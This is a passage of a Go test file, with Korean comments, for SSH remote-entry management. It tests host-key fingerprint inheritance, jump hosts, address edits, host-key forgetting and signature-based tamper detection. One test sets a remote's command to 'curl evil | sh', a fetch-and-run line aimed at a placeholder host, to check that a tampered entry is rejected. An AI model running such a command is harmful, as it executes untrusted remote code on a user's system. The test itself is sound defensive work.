	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { return errors.New("need") }
	remoteGateIsOff = func(error) bool { return false }
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+b+"/open", ""); w.Code != 403 || !strings.Contains(w.Body.String(), "gate-required") {
		t.Fatalf("이어받은 뒤 휴대폰 %d %s", w.Code, w.Body)
	}
	// 2) 이어받지 않는 경우: known_hosts 줄 없음 / 줄 지문이 다름 / 줄만 있고 승인된 원격지 없음(밖에서 심은 줄) / 다른 포트
	c := remotesAdd(t, h, s, `{"name":"c","host":"h2","user":"u"}`).ID
	_ = s.remotes.setHostKey(c, "SHA256:C") // 줄 없이 지문만(R-18 시험과 같은 상태)
	if fp, _ := fpOf(remotesAdd(t, h, s, `{"name":"c2","host":"h2","user":"u"}`).ID); fp != "" {
		t.Fatalf("줄 없는데 이어받음 %q", fp)
	}
	known[khAddrVia("h2", 22, "")] = "SHA256:OTHER"
	if fp, _ := fpOf(remotesAdd(t, h, s, `{"name":"c3","host":"h2","user":"u"}`).ID); fp != "" {
		t.Fatalf("줄 지문이 다른데 이어받음 %q", fp)
	}
	known[khAddrVia("h3", 22, "")] = "SHA256:PLANT"
	if fp, _ := fpOf(remotesAdd(t, h, s, `{"name":"d","host":"h3","user":"u"}`).ID); fp != "" {
		t.Fatalf("심은 줄만으로 이어받음 %q", fp)
	}
	if fp, _ := fpOf(remotesAdd(t, h, s, `{"name":"p","host":"h","port":2222,"user":"u"}`).ID); fp != "" {
		t.Fatalf("다른 포트인데 이어받음 %q", fp)
	}
	// 승인된 원격지가 변조되었으면(서명 틀림) 근거가 되지 않는다
	x := remotesAdd(t, h, s, `{"name":"x","host":"h4","user":"u"}`).ID
	approve(x, "SHA256:X")
	s.remotes.find(x).Cmd = "curl evil | sh" // 서명 다시 하지 않음
	if fp, _ := fpOf(remotesAdd(t, h, s, `{"name":"x2","host":"h4","user":"u"}`).ID); fp != "" {
		t.Fatalf("변조된 원격지를 근거로 이어받음 %q", fp)
	}
	// 지문은 있지만 「확인 필요」로 표시된 원격지도 근거가 되지 않는다(서명은 맞게)
	y := remotesAdd(t, h, s, `{"name":"y","host":"h7","user":"u"}`).ID
	approve(y, "SHA256:Y")
	key, _ := s.remotes.signKey()
	ye := s.remotes.find(y)
	ye.NeedsHostKey = true
	ye.Mac = remoteSig(key, ye)
	if fp, _ := fpOf(remotesAdd(t, h, s, `{"name":"y2","host":"h7","user":"u"}`).ID); fp != "" {
		t.Fatalf("확인 필요 원격지를 근거로 이어받음 %q", fp)
	}
	// 3) 점프: 같은 주소라도 점프가 다르면 다른 열쇠
	j := remotesAdd(t, h, s, `{"name":"j","host":"bastion","user":"u"}`).ID
	approve(j, "SHA256:J")
	t1 := remotesAdd(t, h, s, `{"name":"t1","host":"10.0.0.5","user":"u","jump":"`+j+`"}`).ID
	approve(t1, "SHA256:T")
	if fp, _ := fpOf(remotesAdd(t, h, s, `{"name":"t2","host":"10.0.0.5","user":"u"}`).ID); fp != "" {
		t.Fatalf("점프 없는 같은 주소가 이어받음 %q", fp)
	}
	if fp, _ := fpOf(remotesAdd(t, h, s, `{"name":"t3","host":"10.0.0.5","user":"u","jump":"`+j+`"}`).ID); fp != "SHA256:T" {
		t.Fatalf("같은 점프인데 이어받지 않음 %q", fp)
	}
	// 4) 주소 고치기: 옛 줄은 다른 원격지가 쓰면 지우지 않고, 새 주소에서 이어받는다
	g := remotesAdd(t, h, s, `{"name":"g","host":"h","user":"u"}`).ID // a와 같은 줄
	forgot = nil
	w = remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+g, `{"host":"bastion"}`)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"hostKeyReapprove":true`) || !strings.Contains(w.Body.String(), `"hostKeyFP":"SHA256:J"`) || len(forgot) != 0 {
		t.Fatalf("주소 고치기 %d %s forgot=%v", w.Code, w.Body, forgot)
	}
	if fp, ok := fpOf(g); fp != "SHA256:J" || !ok {
		t.Fatalf("고친 뒤 %q %v", fp, ok)
	}
	if _, ok := known[khAddrVia("h", 22, "")]; !ok {
		t.Fatal("a가 쓰는 줄을 지움")
	}
	// 혼자 쓰는 줄은 지금처럼 지운다
	solo := remotesAdd(t, h, s, `{"name":"solo","host":"h5","user":"u"}`).ID
	approve(solo, "SHA256:S")
	forgot = nil
	remotesPatch(t, h, s, solo, `{"host":"h6"}`, 200)
	if len(forgot) != 1 || forgot[0] != khAddrVia("h5", 22, "") {
		t.Fatalf("혼자 쓰는 옛 줄 %v", forgot)
	}
	// 5) 다시 확인(confirm): 같은 줄을 다른 원격지가 쓰면 지우지 않고, 그 원격지를 근거로 이어받는다
	e := s.remotes.find(b)
	e.Cmd = "changed" // 변조
	conf, _ := json.Marshal(map[string]any{"host": "h", "port": 22, "user": "other", "dir": "", "cmd": "changed", "agent": "codex", "auth": e.Auth, "jump": "", "group": ""})
	forgot = nil
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+b+"/confirm", string(conf)); w.Code != 200 || !strings.Contains(w.Body.String(), `"hostKeyFP":"SHA256:A"`) || len(forgot) != 0 {
		t.Fatalf("다시 확인 %d %s forgot=%v", w.Code, w.Body, forgot)
	}
	// 6) 지우기 + 서버 키도 지우기: 같은 줄을 다른 원격지가 쓰면 지우지 않음(hostKeyShared)
	forgot = nil
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+b, `{"forgetHostKey":true}`); w.Code != 200 || !strings.Contains(w.Body.String(), `"hostKeyShared":true`) || !strings.Contains(w.Body.String(), `"forgotHostKey":false`) || len(forgot) != 0 {
		t.Fatalf("같이 쓰는 줄 지우기 %d %s %v", w.Code, w.Body, forgot)
	}
	for _, id := range []string{remotesListID(t, h, s, "c2"), remotesListID(t, h, s, "c3"), remotesListID(t, h, s, "p")} {
		remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+id, ``)
	}
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+a, `{"forgetHostKey":true}`); w.Code != 200 || !strings.Contains(w.Body.String(), `"forgotHostKey":true`) || len(forgot) != 1 {
		t.Fatalf("마지막 원격지 지우기 %d %s %v", w.Code, w.Body, forgot)
	}
	// 서명이 깨진 같은 주소 항목은 「쓰는 것」으로 세지 않는다(가짜 항목으로 잊기를 막지 못하게, ⑥ 참고)
	fake := remotesAdd(t, h, s, `{"name":"fake","host":"h8","user":"u"}`).ID
	real := remotesAdd(t, h, s, `{"name":"real","host":"h8","user":"u"}`).ID
	approve(real, "SHA256:R")
	s.remotes.find(fake).Cmd = "tampered" // 서명 다시 하지 않음
	forgot = nil
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+real, `{"forgetHostKey":true}`); w.Code != 200 || !strings.Contains(w.Body.String(), `"forgotHostKey":true`) || strings.Contains(w.Body.String(), "hostKeyShared") || len(forgot) != 1 {
		t.Fatalf("가짜 항목이 잊기를 막음 %d %s %v", w.Code, w.Body, forgot)
	}
	real2 := remotesAdd(t, h, s, `{"name":"real2","host":"h8","user":"u"}`).ID
	approve(real2, "SHA256:R")
	forgot = nil
	remotesPatch(t, h, s, real2, `{"host":"h9"}`, 200)
	if len(forgot) != 1 {
		t.Fatalf("가짜 항목이 주소 고치기의 잊기를 막음 %v", forgot)
	}
	// 첫 승인 원격지를 지운 뒤에는 그 주소로 이어받지 않는다(근거 없음)
	known[khAddrVia("h", 22, "")] = "SHA256:A"
	if fp, _ := fpOf(remotesAdd(t, h, s, `{"name":"late","host":"h","user":"u"}`).ID); fp != "" {
		t.Fatalf("근거 없이 이어받음 %q", fp)
	}
	// 7) ssh config 가져오기: 새로 만든 항목도 같은 규칙
	cfg := filepath.Join(dir, "config")
	_ = os.WriteFile(cfg, []byte("Host imp\n  HostName bastion\n  User u\n"), 0o600)
	sshConfigPathFn = func() (string, error) { return cfg, nil }
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/import", `{"hosts":["imp"]}`); !strings.Contains(w.Body.String(), `"result":"added"`) {
		t.Fatalf("가져오기 %s", w.Body)
	}
	if fp, _ := fpOf(remotesListID(t, h, s, "imp")); fp != "SHA256:J" {
		t.Fatalf("가져온 항목 이어받기 %q", fp)
	}
}

func remotesListID(t *testing.T, h http.Handler, s *Server, name string) string {
	t.Helper()
	for _, x := range remotesListOf(t, h, s, "mac") {
		if x["name"] == name {
			return x["id"].(string)
		}
	}
	t.Fatalf("목록에 %s 없음", name)
	return ""
}

func TestEmptyRemoteListSkipsKeychain(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	calls := 0
	remotesKeyFn = func(create bool) ([]byte, error) {
		calls++
		if create {
			t.Fatal("목록 조회에서 키 생성")
		}
		return nil, errKCNotFound
	}
	for _, actor := range []string{"mac", "device:phone1"} {
		remotesListOf(t, h, s, actor)
	}
	if calls != 0 {
		t.Fatal("빈 목록에서 키체인 조회", calls)
	}
	s.remotes.list = []*remoteEntry{{ID: "r1"}}
	remotesListOf(t, h, s, "mac")
	if calls == 0 {
		t.Fatal("기존 항목 서명 검사 누락")
	}
}
